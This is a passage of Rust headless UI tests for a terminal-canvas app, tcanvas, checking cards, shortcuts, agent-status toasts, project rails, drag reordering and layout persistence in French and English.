//! Headless UI tests (egui_kittest): the real app, without PTYs or agent.

use std::path::PathBuf;

use egui::{Key, Modifiers, Pos2, Rect, Vec2, pos2};
use egui_kittest::Harness;
use egui_kittest::kittest::Queryable;
use protocol::{AgentEvent, SessionInfo, TermStatus};
use tcanvas::features::agent_link::AgentMode;
use tcanvas::features::terminal_card::Launcher;
use tcanvas::shell::event::Event;
use tcanvas::shell::i18n::{self, Lang};
use tcanvas::shell::world::{Card, World};
use tcanvas::{App, Config};

fn temp_dir(name: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!("tcanvas-ui-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    dir
}

/// Tests check the French UI, whatever the machine's language.
fn harness(dir: &std::path::Path) -> Harness<'static, App> {
    harness_in(dir, Lang::Fr)
}

fn harness_in(dir: &std::path::Path, lang: Lang) -> Harness<'static, App> {
    i18n::set(lang);
    let dir = dir.to_path_buf();
    Harness::builder()
        .with_size(Vec2::new(1400.0, 900.0))
        .with_step_dt(1.0 / 60.0)
        .build_eframe(move |cc| App::new(&cc.egui_ctx, Config { launcher: Launcher::Disabled, agent: AgentMode::Disabled, config_dir: dir, os_toasts: false, update_check: false }))
}

fn steps(h: &mut Harness<'_, App>, n: usize) {
    for _ in 0..n {
        h.step();
    }
}

/// The cards on screen and where they were drawn at the last frame: what a "nothing moved" check
/// compares.
fn screens(h: &Harness<'_, App>) -> Vec<(String, Rect)> {
    h.state().world.cards.iter().filter_map(|c| Some((c.id.clone(), c.screen?))).collect()
}

/// Where the card's tile was drawn at the last frame.
fn screen_of(h: &Harness<'_, App>, id: &str) -> Rect {
    h.state().world.card(id).and_then(|c| c.screen).unwrap_or_else(|| panic!("{id} is not on screen"))
}

thread_local! {
    /// The area each project of a test stands for (`add_project`): `add_card` puts a terminal in the
    /// project whose area holds its spot, as the tests are written with places in mind.
    static AREAS: std::cell::RefCell<Vec<(String, Rect)>> = const { std::cell::RefCell::new(Vec::new()) };
}

fn add_card(h: &mut Harness<'_, App>, name: &str, at: Pos2) -> String {
    // In the project whose area holds that spot, otherwise in the open one.
    let center = at + Vec2::new(250.0, 150.0);
    let inside = AREAS.with(|a| a.borrow().iter().filter(|(_, r)| r.contains(center)).min_by(|x, y| x.1.area().total_cmp(&y.1.area())).map(|(id, _)| id.clone()));
    let inside = inside.filter(|id| h.state().world.project(id).is_some());
    let project = inside.or_else(|| h.state().world.space.clone()).unwrap_or_else(|| add_project(h, "terminals", Rect::from_min_size(at, Vec2::new(500.0, 300.0))));
    let world: &mut World = &mut h.state_mut().world;
    let mut card = Card::new(Some(format!("/home/me/{name}")));
    card.name = Some(name.into());
    card.project = Some(project);
    let id = card.id.clone();
    let project = card.project.clone().expect("in a project");
    world.add_card(card);
    // Every terminal of these tests on screen, whatever the window's size: an even grid.
    world.tiles_mut(&project).expect("its project").apply_preset(tcanvas::features::tiles::Preset::Grid);
    id
}

fn ctrl_shift(h: &Harness<'_, App>, key: Key) {
    h.key_press_modifiers(Modifiers::CTRL | Modifiers::SHIFT, key);
}

/// Opens the menu of the header's branch button (the project's folder is on `main`).
fn branch_menu(h: &mut Harness<'_, App>) {
    h.get_by_label_contains(&(i18n::t().branch_button_a11y)("main", "")).click();
    steps(h, 3);
    assert!(h.query_by_label("Worktrees").is_some(), "the branch menu is open");
}

/// Asks to close the open project, from its menu in the header.
fn ask_to_close(h: &mut Harness<'_, App>, name: &str) {
    h.get_by_label(&project_menu(name)).click();
    steps(h, 3);
    h.get_by_label(i18n::t().close_group_menu).click();
    steps(h, 3);
}

/// Accessibility names of the open project's name and of its menu, in the header.
fn project_title(name: &str) -> String {
    (i18n::t().project_title_a11y)(name)
}

fn project_menu(name: &str) -> String {
    (i18n::t().project_menu_a11y)(name)
}

/// The header: the bar above the tiles.
fn header_rect(h: &Harness<'_, App>) -> Rect {
    let room = h.state().room();
    Rect::from_min_max(pos2(room.min.x, 0.0), pos2(h.ctx.content_rect().max.x, 52.0))
}

#[test]
fn toolbar_button_creates_and_focuses_a_terminal() {
    let dir = temp_dir("button");
    let mut h = harness(&dir);
    steps(&mut h, 2);
    assert!(h.state().world.cards.is_empty());
    h.get_by_label("Terminal").click();
    steps(&mut h, 45);
    let app = h.state();
    assert_eq!(app.world.cards.len(), 1);
    assert_eq!(app.world.focused.as_deref(), Some(app.world.cards[0].id.as_str()));
}

#[test]
fn keyboard_goes_to_focused_terminal_but_shortcuts_stay_global() {
    let dir = temp_dir("keys");
    let mut h = harness(&dir);
    let id = add_card(&mut h, "api", Pos2::ZERO);
    h.state_mut().dispatch(vec![Event::FocusCard(id)]);
    steps(&mut h, 2);
    h.event(egui::Event::Text("abc".into()));
    steps(&mut h, 2);
    assert_eq!(h.state().filters.text, "", "typed text does not leak into the search");
    ctrl_shift(&h, Key::N);
    steps(&mut h, 3);
    assert_eq!(h.state().world.cards.len(), 2, "Ctrl+Shift+N works even with a focused terminal");
}

#[test]
fn search_shortcut_filters_cards() {
    let dir = temp_dir("search");
    let mut h = harness(&dir);
    add_card(&mut h, "api", Pos2::ZERO);
    add_card(&mut h, "blog", pos2(800.0, 0.0));
    steps(&mut h, 2);
    ctrl_shift(&h, Key::F);
    steps(&mut h, 2);
    h.event(egui::Event::Text("blog".into()));
    steps(&mut h, 2);
    let app = h.state();
    assert_eq!(app.filters.text, "blog");
    let matching: Vec<&str> = app.world.cards.iter().filter(|c| app.filters.matches(&app.world, c)).map(|c| c.name.as_deref().unwrap()).collect();
    assert_eq!(matching, vec!["blog"]);
}

#[test]
fn jump_palette_goes_to_the_chosen_terminal() {
    let dir = temp_dir("jump");
    let mut h = harness(&dir);
    add_card(&mut h, "api", Pos2::ZERO);
    let far = add_card(&mut h, "database", pos2(20_000.0, 9_000.0));
    steps(&mut h, 2);
    ctrl_shift(&h, Key::P);
    steps(&mut h, 2);
    assert!(h.state().jump_open());
    h.event(egui::Event::Text("data".into()));
    steps(&mut h, 2);
    h.key_press(Key::Enter);
    steps(&mut h, 45);
    let app = h.state();
    assert!(!app.jump_open());
    assert_eq!(app.world.focused.as_deref(), Some(far.as_str()), "focused at once");
    assert!(app.room().contains_rect(screen_of(&h, &far)), "the card is on screen");
}

/// A card whose coding agent reports `prompt` as its last one.
fn card_with_prompt(h: &mut Harness<'_, App>, prompt: &str) -> String {
    let id = add_card(h, "api", Pos2::ZERO);
    let session = h.state().world.card(&id).unwrap().session();
    let info = SessionInfo {
        session,
        status: TermStatus::Running,
        command: Some("claude".into()),
        cwd: Some("/home/me/api".into()),
        last_exit: None,
        last_duration_secs: None,
        tail: vec![],
        agent_session_id: Some("4f1c".into()),
        agent_transcript: Some("/home/me/.claude/projects/-home-me-api/4f1c.jsonl".into()),
        last_prompt: Some(prompt.into()),
        agent_prompt_mark: None,
        agent_turn_mark: None,
        agent_prompt_head: None,
        agent_turn_head: None,
        waiting_for: None,
        background: false,
        message_to: None,
    };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Session(info))]);
    steps(h, 2);
    id
}

#[test]
fn the_header_shows_the_last_prompt_elided_with_the_full_text_on_hover() {
    let dir = temp_dir("prompt");
    let mut h = harness(&dir);
    let prompt = format!("ajoute le total TTC au PDF {}", "et vérifie les arrondis ".repeat(10));
    let prompt = prompt.trim_end();
    let id = card_with_prompt(&mut h, prompt);
    let card_rect = screen_of(&h, &id);
    let shown = h.get_by_label(&format!("Dernier prompt : {prompt}")).rect();
    assert!(shown.min.y >= card_rect.min.y && shown.max.y <= card_rect.min.y + 28.0 + 1.0, "in the title bar: {shown:?}");
    assert!(shown.max.x < card_rect.max.x, "elided inside the card: {shown:?} {card_rect:?}");

    h.hover_at(shown.center());
    steps(&mut h, 60);
    assert!(h.query_by_label(prompt).is_some(), "full prompt in the tooltip");

    // The prompt does not get in the way of the title bar: a click on it gives the keyboard.
    h.state_mut().dispatch(vec![Event::Unfocus]);
    click_at(&mut h, shown.center());
    assert_eq!(h.state().world.focused.as_deref(), Some(id.as_str()), "clicked on the prompt");

    // No agent prompt: nothing shown.
    let session = h.state().world.card(&id).unwrap().session();
    let info = SessionInfo {
        session,
        status: TermStatus::Idle,
        command: None,
        cwd: None,
        last_exit: None,
        last_duration_secs: None,
        tail: vec![],
        agent_session_id: None,
        agent_transcript: None,
        last_prompt: None,
        agent_prompt_mark: None,
        agent_turn_mark: None,
        agent_prompt_head: None,
        agent_turn_head: None,
        waiting_for: None,
        background: false,
        message_to: None,
    };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Session(info))]);
    steps(&mut h, 2);
    assert!(h.query_by_label_contains("Dernier prompt").is_none());
}

#[test]
fn a_narrow_card_keeps_the_prompt_reachable() {
    let dir = temp_dir("prompt-narrow");
    let mut h = harness(&dir);
    let prompt = "ajoute le total TTC au PDF";
    let id = card_with_prompt(&mut h, prompt);
    // A second terminal beside it takes most of the room.
    add_card(&mut h, "web", Pos2::ZERO);
    let project = h.state().world.card(&id).unwrap().project.clone().unwrap();
    h.state_mut().world.tiles_mut(&project).unwrap().set_ratio(&[], 0.15);
    steps(&mut h, 2);
    let card_rect = screen_of(&h, &id);
    assert!(card_rect.width() < 220.0, "narrow: {card_rect:?}");
    let shown = h.get_by_label(&format!("Dernier prompt : {prompt}")).rect();
    assert!(card_rect.contains_rect(shown), "inside the card: {shown:?} {card_rect:?}");
    assert!(shown.width() >= 8.0, "a hover target: {shown:?}");
    h.hover_at(shown.center());
    steps(&mut h, 60);
    assert!(h.query_by_label(prompt).is_some(), "full prompt in the tooltip");
}

#[test]
fn the_header_prompt_in_english() {
    let dir = temp_dir("prompt-en");
    let mut h = harness_in(&dir, Lang::En);
    card_with_prompt(&mut h, "add the total with taxes to the PDF");
    assert!(h.query_by_label("Last prompt: add the total with taxes to the PDF").is_some());
}

/// Two groups, each with a terminal, the first one open.
fn two_linked_groups(h: &mut Harness<'_, App>) -> (String, String) {
    let api = add_project(h, "api", Rect::from_min_size(pos2(-900.0, -200.0), Vec2::new(600.0, 400.0)));
    add_card(h, "a", pos2(-850.0, -150.0));
    let web = add_project(h, "web", Rect::from_min_size(pos2(300.0, -200.0), Vec2::new(600.0, 400.0)));
    add_card(h, "b", pos2(350.0, -150.0));
    steps(h, 2);
    (api, web)
}

/// Left button press, moves and release.
fn drag(h: &mut Harness<'_, App>, from: Pos2, to: Pos2) {
    h.drag_at(from);
    h.step();
    for k in 1..=10 {
        h.hover_at(from + (to - from) * (k as f32 / 10.0));
        h.step();
    }
    h.drop_at(to);
    steps(h, 2);
}

#[test]
fn the_header_shows_every_group_of_the_chain_in_one_row() {
    let dir = temp_dir("wire-chip");
    let mut h = harness(&dir);
    let (api, web) = two_linked_groups(&mut h);
    let db = add_project(&mut h, "db", Rect::from_min_size(pos2(1500.0, 900.0), Vec2::new(400.0, 300.0)));
    add_project(&mut h, "alone", Rect::from_min_size(pos2(-900.0, 900.0), Vec2::new(400.0, 300.0)));
    h.state_mut().dispatch(vec![Event::AddWire(api.clone(), web.clone()), Event::AddWire(web.clone(), db.clone())]);
    steps(&mut h, 2);
    assert_eq!(h.state().world.space.as_deref(), Some(api.as_str()));
    // db is linked through web: it can be reached directly. Unlinked groups are not listed.
    let (db_chip, web_chip) = (widget_rect(&h, &linked_chip("db")), widget_rect(&h, &linked_chip("web")));
    assert!(h.query_by_label(&linked_chip("alone")).is_none());
    assert!((db_chip.min.y - web_chip.min.y).abs() < 1.0 && db_chip.max.x < web_chip.min.x, "one row, by name: {db_chip:?} {web_chip:?}");
    let title = widget_rect(&h, &project_title("api"));
    assert!(header_rect(&h).contains_rect(db_chip) && db_chip.min.x > title.max.x, "in the header, after the name: {title:?} {db_chip:?}");

    h.get_by_label(&linked_chip("db")).click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.space.as_deref(), Some(db.as_str()));
    assert!(h.query_by_label(&linked_chip("api")).is_some() && h.query_by_label(&linked_chip("web")).is_some());
}

#[test]
fn the_linked_groups_stay_in_the_header() {
    let dir = temp_dir("wire-chip-grid");
    let mut h = harness_in(&dir, Lang::En);
    let (api, web) = two_linked_groups(&mut h);
    h.state_mut().dispatch(vec![Event::AddWire(api.clone(), web.clone())]);
    ctrl_shift(&h, Key::Num1);
    steps(&mut h, 45);
    let chip = widget_rect(&h, &linked_chip("web"));
    assert!(header_rect(&h).contains_rect(chip), "{chip:?}");
    h.get_by_label(&linked_chip("web")).click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.space.as_deref(), Some(web.as_str()));
}

#[test]
fn agent_status_changes_raise_a_clickable_toast() {
    let dir = temp_dir("toast");
    let mut h = harness(&dir);
    let id = add_card(&mut h, "build", pos2(5000.0, 5000.0));
    let session = h.state().world.card(&id).unwrap().session();
    let info = |status| SessionInfo {
        session: session.clone(),
        status,
        command: Some("make".into()),
        cwd: None,
        last_exit: None,
        last_duration_secs: None,
        tail: vec![],
        agent_session_id: None,
        agent_transcript: None,
        last_prompt: None,
        agent_prompt_mark: None,
        agent_turn_mark: None,
        agent_prompt_head: None,
        agent_turn_head: None,
        waiting_for: None,
        background: false,
        message_to: None,
    };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Session(info(TermStatus::Running)))]);
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Session(info(TermStatus::WaitingInput)))]);
    steps(&mut h, 2);
    assert!(h.state().world.card(&id).unwrap().attention);
    assert_eq!(h.state().pending_toasts(), 1);
    h.get_by_label("Attend une réponse").click();
    steps(&mut h, 45);
    let app = h.state();
    assert_eq!(app.world.focused.as_deref(), Some(id.as_str()));
    assert!(!app.world.card(&id).unwrap().attention, "looking at the terminal clears the alert");
    assert_eq!(app.pending_toasts(), 0);
}

#[test]
fn missing_tmux_is_shown_in_the_status_bar() {
    let tmux_missing = || Event::Agent(AgentEvent::Error { problem: protocol::Problem::TmuxMissing { detail: "No such file or directory".into() } });
    for (lang, label) in [(Lang::Fr, "tmux absent"), (Lang::En, "tmux missing")] {
        let dir = temp_dir("tmux-missing");
        let mut h = harness_in(&dir, lang);
        steps(&mut h, 2);
        assert!(h.query_by_label(label).is_none());
        h.state_mut().dispatch(vec![tmux_missing()]);
        steps(&mut h, 2);
        h.get_by_label(label);
    }
}

#[test]
fn missing_shell_hooks_can_be_installed_from_the_status_bar() {
    let hello = |hooks| {
        Event::Agent(AgentEvent::Hello {
            version: "1".into(),
            add_repo: true,
            hooks,
            send_text: true,
            tasks: true,
            task_hooks: None,
            task_links: true,
            worktree_refresh: true,
            review: true,
            merge: true,
            activity: false,
            hooks_outdated: false,
            shell: None,
            usage: false,
        })
    };
    let installs = |h: &Harness<'_, App>| h.state().agent_sent().iter().filter(|c| **c == protocol::AgentCmd::InstallHooks).count();
    for (lang, label, button) in [(Lang::Fr, "hooks", "Installer"), (Lang::En, "hooks", "Install")] {
        let dir = temp_dir("hooks");
        let mut h = harness_in(&dir, lang);
        h.state_mut().dispatch(vec![hello(protocol::Hooks::Unsupported)]);
        steps(&mut h, 2);
        assert!(h.query_by_label(label).is_none(), "fish & co: nothing to offer");

        h.state_mut().dispatch(vec![hello(protocol::Hooks::Missing)]);
        steps(&mut h, 2);
        h.get_by_label(label);
        h.get_by_label(button).click();
        steps(&mut h, 2);
        assert_eq!(installs(&h), 1);
        h.get_by_label(button).click();
        steps(&mut h, 2);
        assert_eq!(installs(&h), 1, "disabled while the agent works");

        // A failure re-enables the button.
        h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Error { problem: protocol::Problem::HooksFailed { detail: "read-only".into() } })]);
        steps(&mut h, 2);
        h.get_by_label(button).click();
        steps(&mut h, 2);
        assert_eq!(installs(&h), 2);

        h.state_mut().dispatch(vec![Event::Agent(AgentEvent::HooksChanged { hooks: protocol::Hooks::Installed, hooks_outdated: false })]);
        steps(&mut h, 2);
        assert!(h.query_by_label(label).is_none());
        assert!(h.query_by_label(button).is_none());
    }
}

#[test]
fn unknown_canvas_sessions_are_adopted() {
    let dir = temp_dir("adopt");
    let mut h = harness(&dir);
    let info = SessionInfo {
        session: "tc_orphan1".into(),
        status: TermStatus::Idle,
        command: None,
        cwd: Some("/srv".into()),
        last_exit: None,
        last_duration_secs: None,
        tail: vec![],
        agent_session_id: None,
        agent_transcript: None,
        last_prompt: None,
        agent_prompt_mark: None,
        agent_turn_mark: None,
        agent_prompt_head: None,
        agent_turn_head: None,
        waiting_for: None,
        background: false,
        message_to: None,
    };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Session(info))]);
    steps(&mut h, 2);
    let app = h.state();
    assert_eq!(app.world.cards.len(), 1);
    assert_eq!(app.world.cards[0].id, "orphan1");
    assert_eq!(app.world.cards[0].cwd.as_deref(), Some("/srv"));
}

#[test]
fn layout_survives_a_restart() {
    let dir = temp_dir("restart");
    let (id, tiles);
    {
        let mut h = harness(&dir);
        id = add_card(&mut h, "persistent", pos2(123.0, 456.0));
        let other = add_card(&mut h, "other", pos2(123.0, 456.0));
        steps(&mut h, 2);
        // The line between them, dragged: a ratio of its own (above the smallest tile).
        let (a, b) = (screen_of(&h, &id), screen_of(&h, &other));
        drag(&mut h, pos2((a.max.x + b.min.x) / 2.0, a.center().y), pos2(a.min.x + 0.4 * (b.max.x - a.min.x), a.center().y));
        h.state_mut().dispatch(vec![Event::NewProject]);
        steps(&mut h, 2);
        tiles = h.state().world.projects[0].tiles.clone();
        assert!(matches!(tiles.root, Some(tcanvas::features::tiles::Node::Split { ratio, .. }) if (ratio - 0.4).abs() < 0.02), "{tiles:?}");
        h.state_mut().save_now();
    }
    let mut h = harness(&dir);
    steps(&mut h, 2);
    let app = h.state();
    let card = app.world.card(&id).expect("card restored");
    assert_eq!(card.name.as_deref(), Some("persistent"));
    assert_eq!(app.world.projects[0].tiles, tiles, "the tiles as they were");
    assert_eq!(app.world.projects.len(), 2);
    std::fs::remove_dir_all(dir).unwrap();
}

/// A project, standing for `area` (see `add_card`).
fn add_project(h: &mut Harness<'_, App>, name: &str, area: Rect) -> String {
    let id = format!("p-{name}");
    AREAS.with(|a| a.borrow_mut().push((id.clone(), area)));
    h.state_mut().world.projects.push(tcanvas::shell::world::Project {
        id: id.clone(),
        name: name.into(),
        color: [94, 129, 244],
        tiles: Default::default(),
        cwd: None,
        templates: Vec::new(),
        messages: Vec::new(),
        worktree_location: None,
        task_settings: Default::default(),
        merge_strategy: None,
        hidden_repos: Vec::new(),
        trusted_repos: Vec::new(),
        added_repos: Vec::new(),
    });
    // As the app would on its next frame, without moving the view.
    h.state_mut().world.space.get_or_insert_with(|| id.clone());
    id
}

/// The project is open and each of its terminals on screen is in the room.
fn shows_project(h: &Harness<'_, App>, id: &str) -> bool {
    let w = &h.state().world;
    w.space.as_deref() == Some(id) && w.members(id).filter_map(|c| c.screen).all(|r| h.state().room().contains_rect(r))
}

#[test]
fn ctrl_shift_digit_opens_that_project_even_from_a_terminal() {
    let dir = temp_dir("project-digit");
    let mut h = harness(&dir);
    let far = Rect::from_min_size(pos2(30_000.0, -8_000.0), Vec2::new(2000.0, 1200.0));
    add_project(&mut h, "one", Rect::from_min_size(Pos2::ZERO, Vec2::splat(800.0)));
    let two = add_project(&mut h, "two", far);
    let id = add_card(&mut h, "in-one", pos2(100.0, 100.0));
    h.state_mut().dispatch(vec![Event::FocusCard(id)]);
    steps(&mut h, 2);
    assert!(!shows_project(&h, &two));
    // Physical key "2" (on AZERTY the logical key is U+00E9).
    h.event(egui::Event::Key { key: Key::Quote, physical_key: Some(Key::Num2), pressed: true, repeat: false, modifiers: Modifiers::CTRL | Modifiers::SHIFT });
    steps(&mut h, 2);
    assert!(shows_project(&h, &two), "project 2 is open");
}

#[test]
fn palette_finds_projects() {
    let dir = temp_dir("project-palette");
    let mut h = harness(&dir);
    let far = Rect::from_min_size(pos2(-25_000.0, 12_000.0), Vec2::new(1500.0, 900.0));
    let billing = add_project(&mut h, "billing", far);
    add_card(&mut h, "api", Pos2::ZERO);
    steps(&mut h, 2);
    ctrl_shift(&h, Key::P);
    steps(&mut h, 2);
    h.event(egui::Event::Text("bill".into()));
    steps(&mut h, 2);
    h.key_press(Key::Enter);
    steps(&mut h, 2);
    assert!(shows_project(&h, &billing));
}

fn order(h: &Harness<'_, App>) -> Vec<String> {
    h.state().world.projects.iter().map(|p| p.name.clone()).collect()
}

#[test]
fn dragging_a_row_reorders_the_projects() {
    let dir = temp_dir("project-row-drag");
    let mut h = harness(&dir);
    for (n, name) in ["api", "web", "db"].into_iter().enumerate() {
        add_project(&mut h, name, Rect::from_min_size(pos2(n as f32 * 2000.0, 0.0), Vec2::new(600.0, 400.0)));
    }
    // The open project's terminals are between its row and the next one.
    add_card(&mut h, "server", pos2(20.0, 20.0));
    steps(&mut h, 2);
    let (api, db) = (widget_rect(&h, &project_row("api")), widget_rect(&h, &project_row("db")));

    drag(&mut h, api.center(), pos2(db.center().x, db.max.y + 10.0));
    assert_eq!(order(&h), ["web", "db", "api"], "dropped after the last row");
    assert_eq!(h.state().world.space.as_deref(), Some("p-api"), "a drag opens nothing");
    let (web, api) = (widget_rect(&h, &project_row("web")), widget_rect(&h, &project_row("api")));
    drag(&mut h, api.center(), pos2(web.center().x, web.min.y + 2.0));
    assert_eq!(order(&h), ["api", "web", "db"], "dropped before the first row");
    // Dropped on its own terminals: it stays.
    let (api, server) = (widget_rect(&h, &project_row("api")), widget_rect(&h, "Terminal server"));
    drag(&mut h, api.center(), server.center());
    assert_eq!(order(&h), ["api", "web", "db"]);

    // A plain click still opens the space without moving anything.
    h.get_by_label(&project_row("db")).click();
    steps(&mut h, 2);
    assert_eq!((order(&h), h.state().world.space.as_deref()), (vec!["api".to_string(), "web".into(), "db".into()], Some("p-db")));
}

#[test]
fn a_row_dragged_in_a_filtered_list_lands_next_to_its_neighbors() {
    let dir = temp_dir("project-row-drag-list");
    let mut h = harness(&dir);
    for (n, name) in ["a", "b", "c", "d", "e"].into_iter().enumerate() {
        let id = add_project(&mut h, name, Rect::from_min_size(pos2(n as f32 * 2000.0, 0.0), Vec2::new(600.0, 400.0)));
        let w = &mut h.state_mut().world;
        w.projects[n].cwd = Some(format!("/home/me/{name}"));
        w.change_counts.insert(id, if "bde".contains(name) { 2 } else { 0 });
    }
    steps(&mut h, 2);
    h.get_by_label("Modifiés 3").click();
    steps(&mut h, 2);
    assert!(h.query_by_label(&project_row("a")).is_none() && h.query_by_label(&project_row("c")).is_none());
    let (d, e) = (widget_rect(&h, &project_row("d")), widget_rect(&h, &project_row("e")));
    drag(&mut h, e.center(), pos2(d.center().x, d.min.y + 2.0));
    assert_eq!(order(&h), ["a", "b", "c", "e", "d"], "right before d, not among the ones out of the list");
}

#[test]
fn a_row_dragged_to_the_edge_scrolls_a_long_list() {
    let dir = temp_dir("project-row-drag-scroll");
    let mut h = harness(&dir);
    many_projects(&mut h, 60);
    steps(&mut h, 3);
    let from = widget_rect(&h, &project_row(&long_name(0))).center();
    let end = pos2(from.x, widget_rect(&h, "Projet").min.y - 14.0);
    h.drag_at(from);
    h.step();
    for k in 1..=10 {
        h.hover_at(from + (end - from) * (k as f32 / 10.0));
        h.step();
    }
    steps(&mut h, 240);
    h.drop_at(end);
    steps(&mut h, 2);
    assert_eq!(h.state().world.projects.last().unwrap().name, long_name(0), "the list scrolled to its end under the dragged row");
}

#[test]
fn right_clicking_a_row_offers_the_group_menu_and_the_sort() {
    for (lang, entries, sort) in [
        (Lang::Fr, ["Nouveau terminal ici", "Renommer (double-clic sur le titre)", "Dossier lié…", "Fermer le projet et ses terminaux…"], "Trier les projets de A à Z"),
        (Lang::En, ["New terminal here", "Rename (double-click the title)", "Linked folder…", "Close the project and its terminals…"], "Sort projects A to Z"),
    ] {
        let dir = temp_dir(&format!("project-row-menu-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        for (n, name) in ["web", "db", "api"].into_iter().enumerate() {
            add_project(&mut h, name, Rect::from_min_size(pos2(n as f32 * 2000.0, 0.0), Vec2::new(600.0, 400.0)));
        }
        steps(&mut h, 2);
        let row = widget_rect(&h, &project_row("db")).center();
        right_click_at(&mut h, row);
        for entry in entries {
            assert!(h.query_by_label(entry).is_some(), "{entry}");
        }
        h.get_by_label(sort).click();
        steps(&mut h, 2);
        assert_eq!(order(&h), ["api", "db", "web"], "{lang:?}");
        assert_eq!(h.state().world.space.as_deref(), Some("p-web"), "sorting opens nothing");

        // The same menu on its square once the rail is collapsed, for the project it is about.
        h.state_mut().dispatch(vec![Event::ToggleRail]);
        steps(&mut h, 3);
        let square = widget_rect(&h, &project_row("web")).center();
        right_click_at(&mut h, square);
        h.get_by_label(entries[3]).click();
        steps(&mut h, 3);
        assert!(h.query_by_label(if lang == Lang::Fr { "Fermer le projet « web » ?" } else { "Close the project “web”?" }).is_some(), "{lang:?}");
    }
}

#[test]
fn keys_pressed_over_an_open_rail_menu_never_reach_the_terminal() {
    let dir = temp_dir("rail-menu-keys");
    let mut h = harness(&dir);
    three_projects(&mut h);
    let card = add_card(&mut h, "server", pos2(20.0, 20.0));
    h.state_mut().dispatch(vec![Event::FocusCard(card.clone())]);
    steps(&mut h, 2);
    let row = widget_rect(&h, &project_row("db")).center();
    right_click_at(&mut h, row);
    assert!(h.query_by_label("Dossier lié…").is_some());
    h.event(egui::Event::Text("x".into()));
    h.step();
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert!(h.query_by_label("Dossier lié…").is_none(), "Escape closes the menu");
    assert!(h.state().cards.written(&card).is_empty(), "nothing typed, nothing interrupted");
    // Then the terminal has the keyboard again.
    h.event(egui::Event::Text("ls".into()));
    steps(&mut h, 2);
    assert_eq!(h.state().cards.written(&card), b"ls");
}

#[test]
fn renaming_a_closed_project_from_the_rail_opens_it_first() {
    let dir = temp_dir("rename-closed");
    let mut h = harness(&dir);
    three_projects(&mut h);
    let card = add_card(&mut h, "server", pos2(20.0, 20.0));
    h.state_mut().dispatch(vec![Event::FocusCard(card.clone())]);
    steps(&mut h, 2);
    let rename = |h: &mut Harness<'_, App>, name: &str| {
        let row = widget_rect(h, &project_row(name)).center();
        right_click_at(h, row);
        h.get_by_label("Renommer (double-clic sur le titre)").click();
        steps(h, 3);
    };
    rename(&mut h, "db");
    assert_eq!(h.state().world.space.as_deref(), Some("p-db"), "its label, where the name is typed, is on screen");
    h.event(egui::Event::Text("Database".into()));
    steps(&mut h, 2);
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    assert_eq!(project_name(&h, "p-db"), "Database");
    assert!(!h.state().projects_editing());

    // The open one, while its terminal has the keyboard: what is typed is only the name.
    h.state_mut().dispatch(vec![Event::EnterSpace("p-api".into()), Event::FocusCard(card.clone())]);
    steps(&mut h, 2);
    rename(&mut h, "api");
    h.event(egui::Event::Text("Backend".into()));
    steps(&mut h, 2);
    // Another project opened meanwhile keeps the name, and gives the keyboard back.
    h.get_by_label(&project_row("web")).click();
    steps(&mut h, 4);
    assert_eq!((project_name(&h, "p-api").as_str(), h.state().world.space.as_deref()), ("Backend", Some("p-web")));
    assert!(!h.state().projects_editing(), "no field left holding the keyboard");
    assert!(h.state().cards.written(&card).is_empty(), "nothing typed in the terminal");
}

#[test]
fn the_rail_opens_a_project_in_one_click() {
    let dir = temp_dir("project-row");
    let mut h = harness(&dir);
    let infra = Rect::from_min_size(pos2(9_000.0, 9_000.0), Vec2::new(1200.0, 800.0));
    add_project(&mut h, "api", Rect::from_min_size(Pos2::ZERO, Vec2::new(1200.0, 800.0)));
    add_project(&mut h, "infra", infra);
    add_card(&mut h, "server", pos2(100.0, 100.0));
    let deploy = add_card(&mut h, "deploy", pos2(9_100.0, 9_100.0));
    steps(&mut h, 2);
    let shown = |h: &Harness<'_, App>| ["server", "deploy"].map(|n| h.query_by_label(&format!("Fermer le terminal {n}")).is_some());
    let in_rail = |h: &Harness<'_, App>| ["server", "deploy"].map(|n| h.query_by_label(&format!("Terminal {n}")).is_some());
    assert_eq!(in_rail(&h), [true, false], "the open project lists its terminals");

    h.get_by_label(&project_row("infra")).click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.space.as_deref(), Some("p-infra"));
    assert!(shows_project(&h, "p-infra"), "the project shows as soon as it opens");
    assert_eq!((shown(&h), in_rail(&h)), ([false, true], [false, true]), "one project at a time");
    assert!(h.query_by_label(&project_menu("api")).is_none(), "the other projects' frames are hidden");
    // Its row again: still there. Its terminal's: there, with the keyboard.
    steps(&mut h, 30);
    h.get_by_label(&project_row("infra")).click();
    steps(&mut h, 3);
    assert!(shows_project(&h, "p-infra"));
    h.get_by_label("Terminal deploy").click();
    steps(&mut h, 45);
    assert_eq!(h.state().world.focused.as_deref(), Some(deploy.as_str()));

    h.get_by_label(&project_row("api")).click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.space.as_deref(), Some("p-api"));
    assert!(h.query_by_label(&project_menu("infra")).is_none());
    assert_eq!(shown(&h), [true, false]);
}

/// Opening a project folds the previous one's terminals: the rows below move up.
#[test]
fn a_double_click_on_a_row_opens_that_project_only() {
    let dir = temp_dir("project-row-double");
    let mut h = harness(&dir);
    for n in 0..8 {
        add_project(&mut h, &format!("p{n}"), Rect::from_min_size(pos2(n as f32 * 3000.0, 0.0), Vec2::new(600.0, 400.0)));
    }
    for n in 0..3 {
        add_card(&mut h, &format!("t{n}"), pos2(20.0 + n as f32 * 10.0, 20.0));
    }
    steps(&mut h, 2);
    let at = widget_rect(&h, &project_row("p1")).center();
    click_at(&mut h, at);
    steps(&mut h, 2);
    assert!(!widget_rect(&h, &project_row("p1")).contains(at) && (2..8).any(|n| widget_rect(&h, &project_row(&format!("p{n}"))).contains(at)), "another row is under the pointer");
    click_at(&mut h, at);
    steps(&mut h, 3);
    assert_eq!(h.state().world.space.as_deref(), Some("p-p1"));
    // A click there later is another one.
    steps(&mut h, 30);
